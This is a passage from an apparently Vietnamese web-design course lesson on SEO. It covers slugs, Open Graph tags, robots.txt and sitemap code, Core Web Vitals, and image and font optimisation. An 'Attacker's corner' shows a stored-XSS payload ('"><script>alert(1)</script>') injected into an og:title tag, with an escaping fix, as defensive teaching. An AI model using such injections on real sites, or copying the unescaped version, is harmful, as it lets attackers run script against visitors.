<div class="pitfall co-tieu-de"><p><strong>Trap — "I wrote a perfect meta description, so I will rank first".</strong> The description does not push you up the ranking. It only affects whether people click when you already appear. Write it for a human: one or two sentences that say what is on the page and why it is useful. Never stuff keywords.</p></div>

<h3>2. Headings, alt text and link text: SEO and accessibility are the same work</h3>
<p>A search bot reads like a blind user with a screen reader: it follows the <em>structure</em>. The same habits serve both (see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d1-8-tro-nang-xuat-ban">lesson 1.8</a>).</p>
<div class="lz-stack">
<div class="lz-layer"><span class="lz-k">h1</span><span class="lz-v">One per page, says what THIS page is. It is a convention, not a law — but it keeps the outline clear for people, teammates and bots.</span></div>
<div class="lz-layer"><span class="lz-k">h2, h3 …</span><span class="lz-v">Sections and sub-sections, in order, never skipping a level (h1 → h4 is a hole in the outline). If you want smaller text, change it in CSS, not by choosing a lower heading.</span></div>
<div class="lz-layer"><span class="lz-k">alt on &lt;img&gt;</span><span class="lz-v">Describes what the picture tells. Purely decorative pictures get <code>alt=""</code> (empty on purpose, so screen readers skip them). A <em>missing</em> alt attribute is different and is an error.</span></div>
<div class="lz-layer"><span class="lz-k">Link text</span><span class="lz-v">"See the full menu of Gac Nho" instead of "click here". Bots use the link text to learn what the target page is about.</span></div>
</div>
<div class="callout warn">Do not write <code>alt</code> like "image", "photo1.jpg" or a list of keywords. Describe the picture the way you would to a friend over the phone.</div>

<h3>3. Friendly URLs: a URL people can read and bots can trust</h3>
<p>Compare <code>/p?id=8841&amp;c=3</code> with <code>/thuc-don/ca-phe-muoi</code>. The second tells a human (and a bot) what it is before opening, looks trustworthy when pasted into chat, and rarely needs to change. Habits that work:</p>
<ul>
<li>lowercase, words joined by <strong>hyphens</strong> (<code>-</code>), not underscores (Google's guide recommends hyphens);</li>
<li>no accents (Vietnamese letters in a URL get percent-encoded and become unreadable: see the last output line below);</li>
<li>short and descriptive, reflecting the folder structure of the site;</li>
<li><strong>stable</strong>: if you must change a URL, answer the old one with a permanent redirect (HTTP 301) to the new one, or the links and ranking you earned point to nothing.</li>
</ul>
<p>The part that trips Vietnamese developers: turning a title into a slug. <code>normalize('NFD')</code> splits "à" into "a" plus an accent mark that we can delete, <strong>but the Vietnamese letter d-with-stroke does not split</strong>, so it must be replaced by hand.</p>
<pre><code class="language-javascript">// Turns a Vietnamese title into a friendly URL (slug): no accents, lowercase, joined with hyphens.
function slugify(title) {
  return title
    .replace(/đ/g, 'd').replace(/Đ/g, 'D')            // the letter d-with-stroke does NOT decompose with normalize → replace it by hand
    .normalize('NFD').replace(/[̀-ͯ]/g, '')   // strip accents (the combining marks)
    .toLowerCase()
    .replace(/[^a-z0-9]+/g, '-')                        // everything that is not a letter/digit → hyphen
    .replace(/^-+|-+$/g, '');                           // trim hyphens at both ends
}
const titles = [
  'Cà phê muối: công thức tại nhà!',
  'Đồ án SWP391 — nhóm 5 người',
  'Học HTML &amp; CSS trong 7 ngày',
  '   Bánh   mì   Sài Gòn   ',
];
for (const t of titles) console.log(JSON.stringify(t) + '  →  /bai-viet/' + slugify(t));
console.log('Quên đổi đ: "' + 'Đồ án'.normalize('NFD').replace(/[̀-ͯ]/g, '') + '" (chữ Đ còn nguyên)');
console.log('URL có dấu bị mã hoá: ' + encodeURI('/thuc-don/cà-phê'));</code></pre>
<p>Run it with <code>node 06-slug.mjs</code>:</p>
<div class="out">"Cà phê muối: công thức tại nhà!"  →  /bai-viet/ca-phe-muoi-cong-thuc-tai-nha
"Đồ án SWP391 — nhóm 5 người"  →  /bai-viet/do-an-swp391-nhom-5-nguoi
"Học HTML &amp; CSS trong 7 ngày"  →  /bai-viet/hoc-html-css-trong-7-ngay
"   Bánh   mì   Sài Gòn   "  →  /bai-viet/banh-mi-sai-gon
Quên đổi đ: "Đo an" (chữ Đ còn nguyên)
URL có dấu bị mã hoá: /thuc-don/c%C3%A0-ph%C3%AA</div>
<div class="pitfall co-tieu-de"><p><strong>Trap — forgetting the d-with-stroke letter.</strong> Without the line <code>.replace(/&#273;/g,'d').replace(/&#272;/g,'D')</code>, NFD cannot decompose that letter (small or capital), so the regex <code>[^a-z0-9]</code> turns it into '-'. The title "&#272;&#7891; &#225;n" becomes "o-an" instead of "do-an". The output line "Quên đổi đ" only proves that the capital letter survives NFD unchanged. Always test a slug function with words that contain that letter.</p></div>

<h3>4. Open Graph: the card you get when you paste a link</h3>
<p><strong>Open Graph</strong> is a small protocol created by Facebook (documented at ogp.me) that lets a page describe itself as a "card". Facebook, Messenger and many chat or social apps read these <code>meta</code> tags to draw the preview; by common observation Zalo does too (there is no official Zalo documentation, so test it yourself with a fresh link). Without them the app guesses from the page, often badly.</p>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Step 1</span><span class="lz-t">You paste a link</span><span class="lz-d">Into Facebook, Zalo, Messenger or Slack.</span></div>
<div class="lz-step"><span class="lz-k">Step 2</span><span class="lz-t">A bot fetches the HTML</span><span class="lz-d">From the app's server, not from your phone. Facebook's bot is called <code>facebookexternalhit</code>.</span></div>
<div class="lz-step"><span class="lz-k">Step 3</span><span class="lz-t">It reads og: tags</span><span class="lz-d">Title, description, image, URL. Usually it reads only the first HTML, it does <strong>not</strong> wait for your JavaScript to run.</span></div>
<div class="lz-step"><span class="lz-k">Step 4</span><span class="lz-t">It draws and remembers the card</span><span class="lz-d">The result is cached, so changing the tags later may not show up at once.</span></div>
</div>
<p>The four tags the Open Graph protocol marks as required: <code>og:title</code>, <code>og:type</code>, <code>og:image</code>, <code>og:url</code>. In practice add <code>og:description</code> too. Rules that save you an afternoon:</p>
<ul>
<li>use <code>property="og:…"</code> (not <code>name=</code>) as the protocol defines;</li>
<li><code>og:image</code> must be an <strong>absolute URL</strong> (<code>https://…</code>), and an image around 1200 × 630 px (ratio about 1.91 : 1) is the usual safe size;</li>
<li>because the bot usually reads only the first HTML, a site that builds its page entirely with JavaScript in the browser (client-side rendering) often shows an empty card. That is one reason frameworks such as Next.js render on the server;</li>
<li>after changing tags, ask the platform to fetch again: Facebook offers the <strong>Sharing Debugger</strong> with a "Scrape Again" button. By common observation (no official Zalo documentation), Zalo and some other apps also cache the preview, so test with a fresh link yourself.</li>
</ul>
<div class="callout ok"><code>twitter:card</code> (value <code>summary_large_image</code>) is the extra tag X (Twitter) reads; when it is missing X falls back to <code>og:</code> tags, so one set of <code>og:</code> tags covers most platforms.</div>
<h4>Attacker's corner: a page title is user input too</h4>
<p>If the title comes from a user (a shop owner naming a product, a student naming a post) and you paste it into <code>&lt;meta content="…"&gt;</code> without escaping, a double quote closes the attribute and the attacker writes their own tags, including a <code>&lt;script&gt;</code>. That is stored XSS (cross-site scripting: the attacker's script runs on your site). Defence: <strong>escape every value you put into HTML</strong>. React and Next.js do this for you in JSX; a hand-built string does not.</p>
<pre><code class="language-javascript">// Builds og:title from a title typed by a USER. Without escaping, an attacker can inject tags into &lt;head&gt;.
const escAttr = (s) =&gt; String(s).replace(/&amp;/g, '&amp;amp;').replace(/"/g, '&amp;quot;').replace(/&lt;/g, '&amp;lt;').replace(/&gt;/g, '&amp;gt;');
const unsafe = (title) =&gt; '&lt;meta property="og:title" content="' + title + '"&gt;';
const safe = (title) =&gt; '&lt;meta property="og:title" content="' + escAttr(title) + '"&gt;';

const title = 'Bán áo "hot" "&gt;&lt;script&gt;alert(1)&lt;/script&gt;';
console.log('KHÔNG thoát :', unsafe(title));
console.log('CÓ thoát    :', safe(title));</code></pre>
<div class="out">KHÔNG thoát : &lt;meta property="og:title" content="Bán áo "hot" "&gt;&lt;script&gt;alert(1)&lt;/script&gt;"&gt;
CÓ thoát    : &lt;meta property="og:title" content="Bán áo &amp;quot;hot&amp;quot; &amp;quot;&amp;gt;&amp;lt;script&amp;gt;alert(1)&amp;lt;/script&amp;gt;"&gt;</div>
<p>The first line is dangerous: the title closed the attribute and a real <code>&lt;script&gt;</code> tag appeared. In the second line the same text became harmless characters (<code>&amp;quot;</code>, <code>&amp;lt;</code>).</p>

<h3>5. robots.txt: a polite sign on the door, not a lock</h3>
<p><strong>robots.txt</strong> is a plain text file at the root of the site (<code>https://example.com/robots.txt</code>) that tells crawlers which paths they should not fetch. Its rules are written down in an internet standard (RFC 9309). Basic lines:</p>
<pre><code class="language-text">User-agent: *
Disallow: /admin/
Disallow: /tim-kiem

Sitemap: https://example.com/sitemap.xml</code></pre>
<p><code>User-agent</code> says which bot the group is for (<code>*</code> = all). <code>Disallow</code> / <code>Allow</code> list path prefixes. <code>Sitemap</code> points to your sitemap. To make the rules concrete, here is a small matcher that follows the standard's idea: it matches prefixes, supports <code>*</code> and <code>$</code>, and <strong>the longest matching rule wins</strong> (when equal, Allow wins).</p>
<pre><code class="language-javascript">// Simulates how a bot reads robots.txt (RFC 9309): prefix match, * and $, the LONGEST rule wins, on a tie Allow wins.
const robotsTxt = [
  'User-agent: *',
  'Disallow: /admin/',
  'Disallow: /tim-kiem',
  'Allow: /admin/tro-giup',
  'Disallow: /*.pdf$',
  '',
  'User-agent: BadBot',
  'Disallow: /',
].join('&#92;n');

function parse(text) {
  const groups = []; let cur = null; let prevWasUA = false;
  for (const raw of text.split('&#92;n')) {
    const line = raw.split('#')[0].trim();
    const i = line.indexOf(':');
    if (i &lt; 0) continue;
    const key = line.slice(0, i).trim().toLowerCase();
    const val = line.slice(i + 1).trim();
    if (key === 'user-agent') {
      if (!prevWasUA) { cur = { agents: [], rules: [] }; groups.push(cur); }
      cur.agents.push(val.toLowerCase()); prevWasUA = true;
    } else if ((key === 'allow' || key === 'disallow') &amp;&amp; cur) {
      cur.rules.push({ type: key, pattern: val }); prevWasUA = false;
    }
  }
  return groups;
}

function toRegex(p) {
  const atEnd = p.endsWith('$');
  const body = (atEnd ? p.slice(0, -1) : p).replace(/[.+?^$()|{}[&#92;]&#92;&#92;]/g, '&#92;&#92;$&amp;').replace(/&#92;*/g, '.*');
  return new RegExp('^' + body + (atEnd ? '$' : ''));
}

function isAllowed(groups, agent, path) {
  const a = agent.toLowerCase();
  const g = groups.find((x) =&gt; x.agents.some((n) =&gt; n !== '*' &amp;&amp; a.includes(n))) || groups.find((x) =&gt; x.agents.includes('*'));
  let best = null;
  for (const r of g.rules) {
    if (r.pattern === '' || !toRegex(r.pattern).test(path)) continue;
    const len = r.pattern.length;
    if (!best || len &gt; best.len || (len === best.len &amp;&amp; r.type === 'allow')) best = { type: r.type, pattern: r.pattern, len };
  }
  if (!best) return { ok: true, why: 'không luật nào khớp' };
  return { ok: best.type === 'allow', why: (best.type === 'allow' ? 'Allow: ' : 'Disallow: ') + best.pattern };
}

const groups = parse(robotsTxt);
const tests = [
  ['Googlebot', '/'], ['Googlebot', '/thuc-don'], ['Googlebot', '/admin/'], ['Googlebot', '/admin/users'],
  ['Googlebot', '/admin/tro-giup'], ['Googlebot', '/tim-kiem?q=abc'], ['Googlebot', '/tai-lieu/de.pdf'],
  ['Googlebot', '/tai-lieu/de.pdf?v=2'], ['BadBot', '/thuc-don'],
];
for (const [agent, path] of tests) {
  const r = isAllowed(groups, agent, path);
  console.log((r.ok ? 'ĐƯỢC ' : 'CHẶN ') + ' ' + agent.padEnd(9) + ' ' + path.padEnd(22) + ' ← ' + r.why);
}</code></pre>
<p>Run it with <code>node 04-robots.mjs</code>:</p>
<div class="out">ĐƯỢC  Googlebot /                      ← không luật nào khớp
ĐƯỢC  Googlebot /thuc-don              ← không luật nào khớp
CHẶN  Googlebot /admin/                ← Disallow: /admin/
CHẶN  Googlebot /admin/users           ← Disallow: /admin/
ĐƯỢC  Googlebot /admin/tro-giup        ← Allow: /admin/tro-giup
CHẶN  Googlebot /tim-kiem?q=abc        ← Disallow: /tim-kiem
CHẶN  Googlebot /tai-lieu/de.pdf       ← Disallow: /*.pdf$
ĐƯỢC  Googlebot /tai-lieu/de.pdf?v=2   ← không luật nào khớp
CHẶN  BadBot    /thuc-don              ← Disallow: /</div>
<p>Read the output slowly: <code>/admin/tro-giup</code> is allowed because the Allow rule (longer) beats the Disallow rule; <code>/tai-lieu/de.pdf</code> is blocked but <code>/tai-lieu/de.pdf?v=2</code> is not, because <code>$</code> means "the URL ends here".</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — thinking robots.txt hides or protects a page.</strong> (1) It is a request: well-behaved bots obey, bad bots ignore it. (2) The file is public, so anyone can read it. (3) <code>Disallow</code> stops <em>fetching</em>, not <em>indexing</em>: a blocked URL can still appear in search if other sites link to it. To keep a page out of search use <code>noindex</code> (and do not block it in robots.txt, otherwise the bot never sees the <code>noindex</code>). To protect a page, require login on the server.</p></div>
<div class="callout danger"><strong>Attacker's corner:</strong> a line such as <code>Disallow: /admin-secret-panel/</code> is a signpost for attackers. Security testers read robots.txt early in a test (the OWASP Web Security Testing Guide lists "review webserver metafiles" as a step). Never rely on an unlisted URL as a secret. Another classic accident: copying a staging robots.txt with <code>Disallow: /</code> to production, so the whole site vanishes from search. Add "check robots.txt" to your release checklist.</div>

<h3>6. sitemap.xml: a list of the pages you want found</h3>
<p>A <strong>sitemap</strong> is an XML file listing your important URLs (and optionally when each one last changed, <code>lastmod</code>). It helps bots discover pages faster, especially new pages or pages few links point to. It does <strong>not</strong> guarantee indexing. Announce it with the <code>Sitemap:</code> line in robots.txt or submit it in Google Search Console (Google's free dashboard for your site). Google uses <code>lastmod</code> if it is truthful, and ignores <code>priority</code> and <code>changefreq</code>.</p>
<pre><code class="language-javascript">// Builds sitemap.xml from a list of pages. Easy to forget: &amp; in a URL must be written &amp;amp; in XML.
const site = 'https://example.com';
const pages = [
  { path: '/', lastmod: '2026-11-01' },
  { path: '/thuc-don/ca-phe-muoi', lastmod: '2026-11-20' },
  { path: '/tim-kiem?loai=ca-phe&amp;gia=thap', lastmod: '2026-10-05' },
  { path: '/lien-he', lastmod: '2026-09-12' },
];
const escXml = (s) =&gt; s.replace(/&amp;/g, '&amp;amp;').replace(/&lt;/g, '&amp;lt;').replace(/&gt;/g, '&amp;gt;').replace(/"/g, '&amp;quot;').replace(/'/g, '&amp;apos;');

const rows = pages.map((p) =&gt;
  '  &lt;url&gt;&#92;n    &lt;loc&gt;' + escXml(site + p.path) + '&lt;/loc&gt;&#92;n    &lt;lastmod&gt;' + p.lastmod + '&lt;/lastmod&gt;&#92;n  &lt;/url&gt;');
const xml = '&lt;?xml version="1.0" encoding="UTF-8"?&gt;&#92;n' +
  '&lt;urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"&gt;&#92;n' + rows.join('&#92;n') + '&#92;n&lt;/urlset&gt;';

console.log(xml);
console.log('---');
console.log('Số URL: ' + pages.length + ' (một tệp sitemap tối đa 50.000 URL hoặc 50 MB chưa nén)');</code></pre>
<p>Run it with <code>node 05-sitemap.mjs</code>:</p>
<div class="out">&lt;?xml version="1.0" encoding="UTF-8"?&gt;
&lt;urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9"&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/&lt;/loc&gt;
    &lt;lastmod&gt;2026-11-01&lt;/lastmod&gt;
  &lt;/url&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/thuc-don/ca-phe-muoi&lt;/loc&gt;
    &lt;lastmod&gt;2026-11-20&lt;/lastmod&gt;
  &lt;/url&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/tim-kiem?loai=ca-phe&amp;amp;gia=thap&lt;/loc&gt;
    &lt;lastmod&gt;2026-10-05&lt;/lastmod&gt;
  &lt;/url&gt;
  &lt;url&gt;
    &lt;loc&gt;https://example.com/lien-he&lt;/loc&gt;
    &lt;lastmod&gt;2026-09-12&lt;/lastmod&gt;
  &lt;/url&gt;
&lt;/urlset&gt;
---
Số URL: 4 (một tệp sitemap tối đa 50.000 URL hoặc 50 MB chưa nén)</div>
<p>Notice the third URL: the <code>&amp;</code> in the query string became <code>&amp;amp;</code> inside the XML. A raw <code>&amp;</code> makes the XML invalid and the whole file can be rejected. All URLs must be absolute and in the same site. One sitemap file may hold at most 50,000 URLs or 50 MB uncompressed; bigger sites split it and list the parts in a sitemap index. Do not put pages that are <code>noindex</code> or redirected into the sitemap: it should list only the pages you want people to find.</p>

<h3>7. Core Web Vitals: three numbers for "fast, responsive, stable"</h3>
<p><strong>Core Web Vitals</strong> are three measurements Google defines for the experience of a real visitor. Learn them as three questions:</p>
<table>
<thead><tr><th>Metric</th><th>Question it answers</th><th>Good</th><th>Needs improvement</th><th>Poor</th></tr></thead>
<tbody>
<tr><td><strong>LCP</strong> — Largest Contentful Paint</td><td>How long until the biggest thing in the first screen (usually the hero image or a big heading) is drawn? "Is it loaded?"</td><td>≤ 2.5 s</td><td>2.5 – 4 s</td><td>&gt; 4 s</td></tr>
<tr><td><strong>INP</strong> — Interaction to Next Paint</td><td>After a click, tap or key press, how long until the screen visibly responds? "Does it react?"</td><td>≤ 200 ms</td><td>200 – 500 ms</td><td>&gt; 500 ms</td></tr>
<tr><td><strong>CLS</strong> — Cumulative Layout Shift</td><td>How much does visible content jump around unexpectedly? "Is it stable?"</td><td>≤ 0.1</td><td>0.1 – 0.25</td><td>&gt; 0.25</td></tr>
</tbody>
</table>
<p>Facts worth knowing: a page is judged "good" for a metric when the <strong>75th percentile</strong> of real visits is within the good range (so most visitors, not just the lucky ones). INP became a Core Web Vital in March 2024, replacing an older metric called FID. INP looks at every click, tap and key press during the visit and reports roughly the slowest one; hovering and scrolling do not count. CLS ignores shifts that happen right after a user's own input (like opening a menu).</p>
<h4>LCP has four parts, so you know what to fix</h4>
<div class="lz-flow">
<div class="lz-step"><span class="lz-k">Part 1</span><span class="lz-t">Server response (TTFB)</span><span class="lz-d">Time until the first byte of HTML arrives. Slow server, no cache, far away.</span></div>
<div class="lz-step"><span class="lz-k">Part 2</span><span class="lz-t">Resource load delay</span><span class="lz-d">Time before the browser even starts downloading the hero image. E.g. the image is set late by JavaScript, or marked lazy.</span></div>
<div class="lz-step"><span class="lz-k">Part 3</span><span class="lz-t">Resource load duration</span><span class="lz-d">How long the download takes. A huge image file makes this long.</span></div>
<div class="lz-step"><span class="lz-k">Part 4</span><span class="lz-t">Element render delay</span><span class="lz-d">Time from download finished to pixels on screen. Render-blocking CSS or JavaScript (see A.2) delays it.</span></div>
</div>
<h4>CLS: how the score is computed</h4>
<p>One layout shift scores <em>impact fraction × distance fraction</em>. Impact = how much of the screen the moving things cover (before and after together); distance = how far they moved, as a fraction of the screen's larger side. Web.dev's example: an element covering half the screen is pushed down by a quarter of the screen height. Impact = 50% + 25% = 0.75, distance = 0.25, score = 0.1875. The page's CLS is the <strong>worst "session window"</strong>: a group of shifts, each less than 1 second after the previous, lasting at most 5 seconds.</p>
<pre><code class="language-javascript">// Core Web Vitals: official thresholds (web.dev) + how one layout shift is scored (CLS).
const LIMITS = {
  LCP: { good: 2.5, poor: 4.0, unit: 's' },    // seconds
  INP: { good: 200, poor: 500, unit: 'ms' },   // milliseconds
  CLS: { good: 0.1, poor: 0.25, unit: '' },    // no unit
};
function rate(metric, value) {
  const n = LIMITS[metric];
  if (value &lt;= n.good) return 'TỐT';
  if (value &lt;= n.poor) return 'CẦN CẢI THIỆN';
  return 'KÉM';
}
// CLS = the WORST session window: shifts less than 1 second apart, one window lasts at most 5 seconds
function cls(shifts) {
  let best = 0, sum = 0, start = null, last = null;
  for (const s of shifts) {
    if (start === null || s.t - last &gt;= 1 || s.t - start &gt;= 5) { start = s.t; sum = 0; }
    sum += s.score; last = s.t; best = Math.max(best, sum);
  }
  return best;
}

console.log('--- phân loại theo ngưỡng ---');
for (const [c, v] of [['LCP', 2.1], ['LCP', 3.4], ['LCP', 5.2], ['INP', 180], ['INP', 350], ['INP', 620], ['CLS', 0.05], ['CLS', 0.18], ['CLS', 0.4]])
  console.log(c + ' = ' + String(v).padEnd(4) + ' ' + LIMITS[c].unit.padEnd(2) + ' → ' + rate(c, v));

console.log('--- một lần xê dịch ---');
// An element half the viewport tall is pushed down by 25% of the viewport height:
// affected area = 50% + 25% = 75% → impact 0.75; distance = 0.25
const score = 0.75 * 0.25;
console.log('impact 0.75 × distance 0.25 = ' + score + ' → ' + rate('CLS', score));

console.log('--- CLS theo cửa sổ phiên ---');
const shifts = [
  { t: 0.8, score: 0.05 }, { t: 1.2, score: 0.04 },   // window 1: 0.09
  { t: 6.0, score: 0.07 }, { t: 6.5, score: 0.08 },   // window 2: 0.15 (the worst)
  { t: 20, score: 0.02 },                               // window 3: 0.02
];
console.log('Tổng mọi lần dịch = ' + shifts.reduce((a, s) =&gt; a + s.score, 0).toFixed(2));
const c = cls(shifts);
console.log('CLS (cửa sổ tệ nhất) = ' + c.toFixed(2) + ' → ' + rate('CLS', c));</code></pre>
<p>Run it with <code>node 07-cwv.mjs</code>:</p>
<div class="out">--- phân loại theo ngưỡng ---
LCP = 2.1  s  → TỐT
LCP = 3.4  s  → CẦN CẢI THIỆN
LCP = 5.2  s  → KÉM
INP = 180  ms → TỐT
INP = 350  ms → CẦN CẢI THIỆN
INP = 620  ms → KÉM
CLS = 0.05    → TỐT
CLS = 0.18    → CẦN CẢI THIỆN
CLS = 0.4     → KÉM
--- một lần xê dịch ---
impact 0.75 × distance 0.25 = 0.1875 → CẦN CẢI THIỆN
--- CLS theo cửa sổ phiên ---
Tổng mọi lần dịch = 0.26
CLS (cửa sổ tệ nhất) = 0.15 → CẦN CẢI THIỆN</div>
<p>A single banner that pushes the page down by about a quarter of the screen already lands in "needs improvement". And notice: the total of all shifts is 0.26, but the CLS reported is 0.15, the worst window.</p>

<h3>8. Measuring: lab data vs field data</h3>
<p>There are two kinds of measurement and mixing them up causes many arguments:</p>
<ul>
<li><strong>Lab data</strong> (<strong>Lighthouse</strong>): you load the page yourself under simulated conditions (a mid-range phone, a slow network). Repeatable, good for debugging, but it is one imaginary visitor. Lighthouse has four categories: Performance, Accessibility, Best Practices, SEO. Because there is no real user clicking, it cannot measure INP; it reports <strong>TBT</strong> (Total Blocking Time: how long JavaScript blocked the main thread) as a stand-in.</li>
<li><strong>Field data</strong> (<strong>CrUX</strong>, Chrome User Experience Report): measurements from real Chrome users who visited, collected over a rolling 28 days. It is the number Google looks at. It only exists if the site has enough visitors.</li>
</ul>
<p><strong>PageSpeed Insights</strong> (pagespeed.web.dev) shows both on one page: real-user data at the top (if available) and a Lighthouse run below. Chrome DevTools has Lighthouse built in (tab "Lighthouse") and a <strong>Performance</strong> panel that marks LCP and layout shifts on a timeline.</p>
<div class="callout warn">A Lighthouse SEO score of 100 only means the <em>technical basics</em> are in place (title, description, alt, crawlable, valid robots.txt…). It says nothing about whether your content deserves to rank. And a Performance score on your own fast laptop is not what a visitor on a cheap phone sees. Run it in an Incognito window (so extensions do not distort it) and trust field data when you have it.</div>

<h3>9. Optimising images: the usual cause of both slow LCP and high CLS</h3>
<p>On most pages the LCP element is an image. Five habits, in order of value:</p>
<ol>
<li><strong>Right size and format.</strong> Do not ship a 4000-pixel photo into a 600-pixel box. Modern formats WebP and AVIF are usually smaller than JPEG at similar quality; give a fallback with <code>&lt;picture&gt;</code> if you must support old browsers. Responsive <code>srcset</code>: <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d4-3-anh-chu-linh-hoat">lesson 4.3</a>. To convert files in bulk with code, see <a href="/courses/media-processing">Media Processing (Sharp + FFmpeg)</a>.</li>
<li><strong>Always give <code>width</code> and <code>height</code></strong> (the real pixel size). The browser then reserves the right box before the file arrives, so nothing jumps. This is the single cheapest CLS fix. You can also set <code>aspect-ratio</code> in CSS.</li>
<li><strong>Lazy-load only what is below the first screen</strong>: <code>loading="lazy"</code> on pictures far down the page. <strong>Never</strong> on the hero image: it delays the very thing LCP measures.</li>
<li><strong>Tell the browser the hero is important</strong>: <code>fetchpriority="high"</code> on the LCP image so it downloads early. Older browsers ignore the attribute, so it is safe.</li>
<li><strong>Do not hide the hero in CSS or set it with JavaScript</strong>: the browser can only start downloading after that code runs (this is "resource load delay" from part 2).</li>
</ol>
<pre><code class="language-html">&lt;!-- hero image: big, above the fold --&gt;
&lt;img src="/anh/hero.webp" alt="A cup of salted coffee, seen from above"
     width="1200" height="630" fetchpriority="high"&gt;

&lt;!-- gallery image: far below --&gt;
&lt;img src="/anh/gallery-1.webp" alt="Window seat at the shop"
     width="800" height="600" loading="lazy" decoding="async"&gt;</code></pre>
<p><code>decoding="async"</code>: lets the browser decode the image without blocking the painting of other parts; it is only an optimisation hint, not required.</p>
<div class="pitfall co-tieu-de"><p><strong>Trap — "put loading=lazy on every image to be fast".</strong> Lazy loading the hero image makes LCP <em>worse</em>, because the browser waits until layout to decide the image is visible. Lazy is for pictures the visitor has not scrolled to yet. And lazy does not fix CLS; <code>width</code>/<code>height</code> does.</p></div>

<h3>10. Optimising fonts: text that appears fast and does not jump</h3>
<p>A web font is a file the browser downloads before it can draw text in it. While waiting it either shows nothing (invisible text) or shows a fallback font and later swaps (which can move the text: a layout shift).</p>
<ul>
<li>Use the <strong>WOFF2</strong> format (the compact modern one) and keep few families and weights.</li>
<li><code>font-display: swap</code> shows fallback text immediately, then swaps when the font arrives. Readers see words at once.</li>
<li>Preload the one font used above the fold, with <code>crossorigin</code> (required for fonts even from your own site).</li>
<li>Use a <strong>subset</strong> that includes Vietnamese. A font without Vietnamese glyphs makes the browser draw accented letters with a fallback font and the text looks broken.</li>
<li>Pick a fallback font with similar width so the swap moves less; advanced CSS descriptors such as <code>size-adjust</code> help, but check the browser support table on MDN before relying on them.</li>
</ul>
<pre><code class="language-html">&lt;link rel="preload" href=&quot;/fonts/be-vietnam-pro-400.woff2" as="font" type="font/woff2" crossorigin&gt;
&lt;style&gt;
  @font-face {
    font-family: "Be Vietnam Pro";
    src: url("/fonts/be-vietnam-pro-400.woff2") format("woff2");
    font-weight: 400;
    font-display: swap;
  }
  body { font-family: "Be Vietnam Pro", system-ui, sans-serif; }
&lt;/style&gt;</code></pre>
<p>Last thought on JavaScript: heavy scripts, especially third-party ones (ads, chat widgets, trackers), are the usual reason INP is poor, because they keep the main thread busy when the user taps. Load non-essential scripts with <code>defer</code> or after the page is usable (see <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-2-trinh-duyet-ve">A.2</a>), and remove what you do not need.</p>

<h3>One more question: does a React (single-page) site have SEO problems?</h3>
<p>Googlebot can run JavaScript, but it does so as a later step, so a page whose content only exists after JavaScript runs is indexed more slowly and less reliably. Share-preview bots usually do not run JavaScript at all. That is why sites that care about SEO and share cards render the HTML on the server (SSR) or at build time (SSG): Next.js is the common choice (<a href="/courses/nextjs">Next.js course</a>). You will meet the React side in <a href="/academy/courses/web-design/learn?lessonSlug=wed201c-d7-5-sang-react">A.5</a> and in <a href="/academy/courses/front-end-web-development-with-react">FER202</a>. For lazy loading inside React, see <a href="/courses/react/learn?lessonSlug=rx-8-3-lazy">React 8.3</a>.</p>

<h3>Hands-on, step by step: audit a bad page, fix it, then measure it</h3>
<p>Make a folder <code>seo-lab</code> in VS Code. You need Node (already installed in earlier lessons) and Chrome or Edge.</p>
<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Create the bad page and look at it</div><div class="lz-nsub">Save the code below as <code>01-trang-xau.html</code> and save the SVG picture shown after it as <code>01-hero.svg</code> next to it. Double-click to open. The tab shows a bland one-word title and nothing looks obviously wrong. That is the trap: <strong>bad SEO is invisible</strong>.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Let a script find what your eyes cannot</div><div class="lz-nsub">Save <code>03-audit.mjs</code> (code below) and run it on the bad page. It prints one line per check.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">Fix, then run again until the page passes</div><div class="lz-nsub">Save <code>02-trang-tot.html</code> and compare the two files side by side in VS Code (right-click → Select for Compare). The audit goes from 1/12 to 12/12.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">See it in DevTools and in the real world</div><div class="lz-nsub">Open the fixed page, press F12, tab <strong>Elements</strong>: expand <code>&lt;head&gt;</code> and find your tags. Then open a real site, right-click → "View page source" (this is the raw HTML a bot sees, different from the Elements tab, which shows the page after JavaScript). Use Ctrl+F / Cmd+F and search for <code>og:title</code>. Try cuongthai.com and a site you like.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">Run Lighthouse</div><div class="lz-nsub">Serve the folder (VS Code "Live Server" extension, or in a terminal <code>npx serve .</code> and answer y). Open it in an Incognito window, F12 → tab <strong>Lighthouse</strong> → choose Mobile and the categories Performance, Accessibility, SEO → "Analyze page load". You will see round gauges and, under SEO, a list of passed and failed audits. Do it for the bad page and for the fixed page.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Watch a layout shift happen</div><div class="lz-nsub">Open <code>09-cls-xau.html</code> in the served folder: after 1.5 s a banner pops in and the text jumps down; after 2.5 s a picture loads and pushes the last paragraph. Then open <code>10-cls-tot.html</code>: same events, nothing moves. In DevTools → Performance → click the reload-record button and look at the <strong>Layout Shifts</strong> row (red bars; click one to see its score). Optional: DevTools menu ⋮ → More tools → Rendering → tick "Layout Shift Regions" to see blue flashes on moved areas. Note: Lighthouse may not catch the two shifts at 1.5 s and 2.5 s (it may stop recording once it considers the page loaded). If CLS shows 0 or a tiny value for both pages, use the Performance → Layout Shifts row and record about 5 seconds.</div></div></div>
</div>
<p>Step 1: the bad page, and the SVG picture it refers to.</p>
<pre><code class="language-html">&lt;!DOCTYPE html&gt;
&lt;html&gt;
&lt;head&gt;
  &lt;meta charset="utf-8"&gt;
  &lt;title&gt;Trang chủ&lt;/title&gt;
&lt;/head&gt;
